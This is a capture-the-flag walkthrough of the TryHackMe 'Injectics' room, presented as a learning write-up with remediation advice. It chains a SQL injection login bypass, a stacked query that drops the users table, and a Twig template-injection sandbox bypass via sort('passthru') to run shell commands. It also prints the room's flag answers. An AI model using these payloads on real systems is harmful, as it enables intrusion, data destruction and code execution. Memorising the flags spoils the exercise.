# TryHackMe: Injectics — Walkthrough

**Target:** 10.144.142.245 (Injectics Leaderboard)
**Attack box:** WSL Kali over the THM VPN
**Theme:** Chaining multiple injection classes: SQLi auth bypass → stacked-query SQLi → Twig SSTI → RCE

| Question | Answer |
|---|---|
| What is the flag value after logging into the admin panel? | `THM{INJECTICS_ADMIN_PANEL_007}` |
| What is the content of the hidden text file in the flags folder? | `THM{5735172b6c147f4dd649872f73e0fdea}` |

---

## 1. Recon

I started with a full TCP scan so I wouldn't miss anything on a high port.

```bash
nmap -sC -sV -p- --min-rate 2000 10.144.142.245 -oN injectics.nmap
```

I found only two ports: **22** (OpenSSH 8.2p1) and **80** (Apache 2.4.41, title "Injectics Leaderboard", PHPSESSID cookie). That meant a PHP web app, and since the room is literally called *Injectics*, I expected an injection chain on port 80. SSH would only matter if I needed a foothold later.

## 2. Reading the page source

Before reaching for a directory brute-forcer, I grepped the homepage for comments, links and scripts. On small CTF apps the developer usually leaves something behind.

```bash
curl -s http://10.144.142.245/ | grep -iE "<!--|href|src|action|mail|\.php|\.js"
```

Two things stood out: a `login.php` link and this comment:

```html
<!-- Mails are stored in mail.log file-->
```

## 3. The mail.log leak

```bash
curl -s http://10.144.142.245/mail.log
```

This was the key to the whole first half. It was an email from dev to superadmin explaining that an **InjecticsService** checks the database every minute. If the `users` table is **deleted or corrupted**, the service re-inserts default credentials:

| Email | Password |
|---|---|
| superadmin@injectics.thm | superSecurePasswd101 |
| dev@injectics.thm | devPasswd123 |

I assumed those creds wouldn't work as-is, because they're only seeded *after* the table is wiped. That gave me the plan: get any SQL injection I could, drop `users`, let the service restore it, then log in as superadmin.

## 4. Finding how the login works

```bash
curl -s http://10.144.142.245/login.php | grep -iE "<form|action|input|script|href|<!--"
```

I learned two things here: there's a separate **`adminLogin007.php`**, and the user login form is submitted by **`script.js`** instead of a normal form action.

```bash
curl -s http://10.144.142.245/script.js
```

The JS POSTs `username`, `password` and `function=login` to **`functions.php`**. Before that, it checks the username against a blacklist: `or`, `and`, `union`, `select`, `"`, `'`.

That blacklist only runs in the browser, so posting directly with curl skips it entirely. To be safe in case the server copied the same filter, I used `||` instead of `OR`.

## 5. SQLi auth bypass

```bash
curl -s -c cj.txt -X POST http://10.144.142.245/functions.php \
  --data-urlencode "username=' || 1=1-- -" \
  --data-urlencode "password=x" \
  --data-urlencode "function=login"
```

```json
{"status":"success","message":"Login successful","is_admin":"true","first_name":"dev",...,"redirect_link":"dashboard.php?isadmin=false"}
```

I was logged in as **dev**. I saved the session cookie in `cj.txt` for the next steps.

## 6. Finding a stacked-query injection point

```bash
curl -s -b cj.txt "http://10.144.142.245/dashboard.php?isadmin=false" | grep -iE "<form|input|href|action|<!--|flag|edit"
```

The dashboard is the medal leaderboard. Each row has an **Edit** link to `edit_leaderboard.php?rank=N&country=X`. An edit form means an `UPDATE` query, which is the natural place to stack a second statement.

```bash
curl -s -b cj.txt "http://10.144.142.245/edit_leaderboard.php?rank=1&country=USA" | grep -iE "<form|input|name=|action"
```

The form POSTs `rank`, `country`, `gold`, `silver` and `bronze`. The medal counts are numeric, so they're probably put into the query unquoted (`SET gold=22, ...`). That means I could close the statement with `;` and add my own without escaping any quotes.

## 7. Dropping the users table

My first attempt piped the response into a keyword grep and printed **nothing**. I couldn't tell whether that meant a redirect (lost session) or just text that didn't match my grep. So I re-ran it with `-i` to see the raw response:

```bash
curl -s -i -b cj.txt -X POST http://10.144.142.245/edit_leaderboard.php \
  --data-urlencode "rank=1" --data-urlencode "country=" \
  --data-urlencode "gold=22; DROP TABLE users -- -" \
  --data-urlencode "silver=21" --data-urlencode "bronze=12345" | head -40
```
HTTP/1.1 200 OK
...
Seems like database or some important table is deleted. InjecticsService is running to restore it. Please wait for 1-2 minutes.


The stacked query worked and `users` was gone. The message just didn't contain any of the words I'd grepped for. Lesson: when a grep comes back empty, look at the raw response before deciding the attack failed.

## 8. Admin panel login → Flag 1

After waiting about a minute for the service to re-seed the table, I logged into the hidden admin login with the superadmin creds from `mail.log`:

```bash
curl -s -c admin.txt -X POST http://10.144.142.245/adminLogin007.php \
  --data-urlencode "mail=superadmin@injectics.thm" \
  --data-urlencode "pass=superSecurePasswd101" -i | grep -iE "location|success|flag|THM|error|invalid"
```

`Location: dashboard.php` meant the login worked.

```bash
curl -s -b admin.txt http://10.144.142.245/dashboard.php | grep -iE "THM\{|flag|href=|<!--"
```

**Flag 1:** `THM{INJECTICS_ADMIN_PANEL_007}`

The admin dashboard also showed a new nav link: **`update_profile.php`**.

## 9. Testing the profile for SSTI

The admin dashboard shows "Welcome, *firstname*!". When an app echoes a user-editable name on another page, I test for template injection, and in PHP apps that usually means Twig.

```bash
curl -s -b admin.txt http://10.144.142.245/update_profile.php | grep -iE "<form|input|name=|action"
```

The form fields are `email`, `fname` and `lname`. I set `fname` to a math expression and reloaded the dashboard:

```bash
curl -s -b admin.txt -X POST http://10.144.142.245/update_profile.php \
  --data-urlencode "email=superadmin@injectics.thm" \
  --data-urlencode "fname={{7*7}}" --data-urlencode "lname=" >/dev/null
curl -s -b admin.txt http://10.144.142.245/dashboard.php | grep -iE "welcome|49|7\*7"
```

Welcome, 49!


The expression was evaluated, so this is **Twig SSTI**.

## 10. SSTI → RCE

Twig in these rooms usually runs sandboxed, with direct calls like `system` blocked. The well-known way around it is the `sort` filter. It accepts an arrow function or a **callable name**, and calls it with two array elements as arguments. Passing `'passthru'` makes Twig run `passthru('<cmd>', '')`, which executes the command and prints its output straight into the page.

```bash
curl -s -b admin.txt -X POST http://10.144.142.245/update_profile.php \
  --data-urlencode "email=superadmin@injectics.thm" \
  --data-urlencode "fname={{['ls -la flags','']|sort('passthru')}}" \
  --data-urlencode "lname=" >/dev/null
curl -s -b admin.txt http://10.144.142.245/dashboard.php | grep -iA10 "welcome"
```

Welcome, total 12
drwxrwxr-x 2 ubuntu ubuntu 4096 Jul 18 2024 .
drwxr-xr-x 6 ubuntu ubuntu 4096 Jul 31 2024 ..
-rw-rw-r-- 1 ubuntu ubuntu 38 Jul 18 2024 5d8af1dc14503c7e4bdc8e51a3469f48.txt
Array!


(The trailing `Array` is Twig printing the sorted array after `passthru` has already written the command output.)

## 11. Flag 2

```bash
curl -s -b admin.txt -X POST http://10.144.142.245/update_profile.php \
  --data-urlencode "email=superadmin@injectics.thm" \
  --data-urlencode "fname={{['cat flags/5d8af1dc14503c7e4bdc8e51a3469f48.txt','']|sort('passthru')}}" \
  --data-urlencode "lname=" >/dev/null
curl -s -b admin.txt http://10.144.142.245/dashboard.php | grep -i "welcome"
```

**Flag 2:** `THM{5735172b6c147f4dd649872f73e0fdea}`

---

## Attack chain summary

1. Homepage HTML comment → `/mail.log` → default creds, plus the fact that they're restored when `users` is dropped
2. Client-side-only keyword filter → bypassed by posting directly to `functions.php` → `' || 1=1-- -` login as dev
3. Unquoted numeric field in `edit_leaderboard.php` → stacked query `; DROP TABLE users` → InjecticsService re-seeds the defaults
4. `adminLogin007.php` as superadmin → **Flag 1**
5. Profile `fname` rendered by Twig → `{{7*7}}` = 49 → `sort('passthru')` sandbox bypass → RCE → **Flag 2**

## Takeaways / remediation

- Never leave logs or internal mail in the web root, and never auto-restore *known* default credentials.
- Client-side input filtering is not a security control. Use parameterized queries on the server.
- Disable stacked queries (e.g. don't use `multi_query`) and give the web DB user least privilege (no `DROP`).
- Never pass user input into a template as template source. Render it as data, and harden the Twig sandbox policy so filters like `sort`, `map` and `filter` can't take arbitrary callables.
